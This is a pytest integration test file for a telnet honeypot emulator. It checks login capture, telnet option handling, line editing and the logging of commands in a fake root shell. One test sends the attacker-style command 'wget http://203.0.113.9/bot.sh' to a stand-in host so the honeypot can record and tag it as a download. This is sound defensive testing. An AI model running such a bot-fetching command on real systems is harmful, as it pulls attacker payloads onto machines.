import asyncio
import contextlib

import pytest

from honeypot.plugins.base import InteractionLevel
from honeypot.telemetry.events import EventType
from tests.integration.conftest import PluginStarter, RunningPlugin

IAC, WILL, WONT, DO, DONT, SB, SE = 255, 251, 252, 253, 254, 250, 240
FAST = {"failure_delay_seconds": 0}


class TelnetClient:
    def __init__(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        self.reader = reader
        self.writer = writer
        self.received = bytearray()

    async def send(self, data: bytes) -> None:
        self.writer.write(data)
        await self.writer.drain()

    async def expect(self, marker: bytes, seconds: float = 5.0) -> bytes:
        """Read until ``marker`` has been received and return everything up to it."""
        async with asyncio.timeout(seconds):
            while marker not in self.received:
                chunk = await self.reader.read(4096)
                if not chunk:
                    raise EOFError(bytes(self.received))
                self.received += chunk
        index = self.received.index(marker) + len(marker)
        data = bytes(self.received[:index])
        del self.received[:index]
        return data

    async def read_all(self, seconds: float = 5.0) -> bytes:
        async with asyncio.timeout(seconds):
            while chunk := await self.reader.read(4096):
                self.received += chunk
        data = bytes(self.received)
        self.received.clear()
        return data

    async def login(self, username: bytes, password: bytes) -> bytes:
        await self.expect(b"login: ")
        await self.send(username + b"\r\n")
        await self.expect(b"Password: ")
        await self.send(password + b"\r\n")
        return await self.expect(b"# ") if username == b"root" else b""


@pytest.fixture
async def telnet(start_plugin: PluginStarter) -> RunningPlugin:
    return await start_plugin("telnet", FAST)


async def connect(running: RunningPlugin) -> TelnetClient:
    reader, writer = await asyncio.open_connection("127.0.0.1", running.port())
    return TelnetClient(reader, writer)


async def close(client: TelnetClient) -> None:
    client.writer.close()
    with contextlib.suppress(ConnectionError):
        await client.writer.wait_closed()


async def test_negotiates_echo_and_shows_the_banner(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    greeting = await client.expect(b"login: ")
    assert greeting.startswith(bytes([IAC, WILL, 1, IAC, WILL, 3]))
    assert b"Ubuntu 20.04.6 LTS\r\n" in greeting
    assert greeting.endswith(b"web01 login: ")
    await close(client)


async def test_refuses_other_options(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    await client.expect(b"login: ")
    # Terminal type (24) and window size (31) are refused; the subnegotiation is skipped.
    await client.send(bytes([IAC, DO, 24, IAC, WILL, 31, IAC, SB, 31, 0, 80, 0, 24, IAC, SE]))
    await client.send(b"root\r\n")
    data = await client.expect(b"Password: ")
    assert bytes([IAC, WONT, 24]) in data
    assert bytes([IAC, DONT, 31]) in data
    await close(client)
    await telnet.flush()
    (attempt,) = telnet.events(EventType.AUTHENTICATION_ATTEMPT)
    assert attempt.data["username"] == "root"


async def test_records_failed_logins_and_disconnects(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    for attempt in range(3):
        await client.expect(b"login: ")
        await client.send(f"admin{attempt}\r\n".encode())
        await client.expect(b"Password: ")
        await client.send(b"secret\r\n")
        await client.expect(b"Login incorrect\r\n")
    assert await client.read_all() == b""
    await close(client)
    await telnet.flush()
    attempts = telnet.events(EventType.AUTHENTICATION_ATTEMPT)
    assert [event.data["username"] for event in attempts] == ["admin0", "admin1", "admin2"]
    assert all(event.data["password"] == "secret" for event in attempts)
    assert not telnet.events(EventType.AUTHENTICATION_SUCCESS)
    (started,) = telnet.events(EventType.SESSION_STARTED)
    assert started.data["interaction_level"] == InteractionLevel.SYSTEM


async def test_password_is_not_echoed(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    await client.expect(b"login: ")
    await client.send(b"admin\r\n")
    echoed = await client.expect(b"Password: ")
    assert b"admin" in echoed
    await client.send(b"hunter2\r\n")
    after = await client.expect(b"login: ")
    assert b"hunter2" not in after
    await close(client)


async def test_shell_session(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    welcome = await client.login(b"root", b"toor")
    assert b"Welcome to Ubuntu 20.04.6 LTS" in welcome
    assert welcome.endswith(b"root@web01:~# ")
    await client.send(b"uname -m; cd /tmp\r\n")
    output = await client.expect(b"root@web01:/tmp# ")
    assert b"x86_64\r\n" in output
    await client.send(b"wget http://203.0.113.9/bot.sh\r\n")
    output = await client.expect(b"# ")
    assert b"Connection refused" in output
    await client.send(b"exit\r\n")
    assert b"logout" in await client.read_all()
    await close(client)
    await telnet.flush()
    (success,) = telnet.events(EventType.AUTHENTICATION_SUCCESS)
    assert success.data == {"method": "password", "username": "root"}
    commands = telnet.events(EventType.COMMAND_EXECUTED)
    assert [event.data["command"] for event in commands] == [
        "uname -m; cd /tmp",
        "wget http://203.0.113.9/bot.sh",
        "exit",
    ]
    assert commands[0].data["working_directory"] == "/root"
    assert "command:recon" in commands[0].tags
    assert "command:download" in commands[1].tags


async def test_line_editing(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    await client.login(b"root", b"x")
    # Backspace, an arrow key and Ctrl-U are applied before the line is run.
    await client.send(b"echo abx\x7fc\x1b[A\r\n")
    output = await client.expect(b"# ")
    assert b"\r\nabc\r\n" in output
    await client.send(b"garbage\x15echo ok\r\n")
    output = await client.expect(b"# ")
    assert b"\r\nok\r\n" in output
    await client.send(b"echo never\x03")
    output = await client.expect(b"# ")
    assert b"^C" in output
    await client.send(b"\x04")
    assert b"logout" in await client.read_all()
    await close(client)
    await telnet.flush()
    commands = [event.data["command"] for event in telnet.events(EventType.COMMAND_EXECUTED)]
    assert commands == ["echo abc", "echo ok"]


async def test_password_prompt_inside_the_shell(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    await client.login(b"root", b"x")
    await client.send(b"passwd\r\n")
    await client.expect(b"New password: ")
    await client.send(b"n3wpass\r\n")
    prompt = await client.expect(b"Retype new password: ")
    assert b"n3wpass" not in prompt
    await client.send(b"n3wpass\r\n")
    output = await client.expect(b"# ")
    assert b"password updated successfully" in output
    assert b"n3wpass" not in output
    await close(client)
    await telnet.flush()
    commands = telnet.events(EventType.COMMAND_EXECUTED)
    assert [(event.data["command"], event.data.get("prompt")) for event in commands] == [
        ("passwd", None),
        ("n3wpass", "New password:"),
        ("n3wpass", "Retype new password:"),
    ]
    assert all("command:credential-change" in event.tags for event in commands)


async def test_capture_only_mode(start_plugin: PluginStarter) -> None:
    running = await start_plugin("telnet", {"credentials": [], **FAST})
    client = await connect(running)
    await client.expect(b"login: ")
    await client.send(b"root\r\nroot\r\n")
    await client.expect(b"Login incorrect")
    await close(client)
    await running.flush()
    (started,) = running.events(EventType.SESSION_STARTED)
    assert started.data["interaction_level"] == InteractionLevel.APPLICATION
    assert not running.events(EventType.AUTHENTICATION_SUCCESS)


async def test_escaped_iac_in_data(telnet: RunningPlugin) -> None:
    client = await connect(telnet)
    await client.expect(b"login: ")
    await client.send(b"a" + bytes([IAC, IAC]) + b"b\r\n")
    await client.expect(b"Password: ")
    await client.send(b"p\r\n")
    await client.expect(b"login: ")
    await close(client)
    await telnet.flush()
    (attempt,) = telnet.events(EventType.AUTHENTICATION_ATTEMPT)
    assert attempt.data["username"] == "a\udcffb"
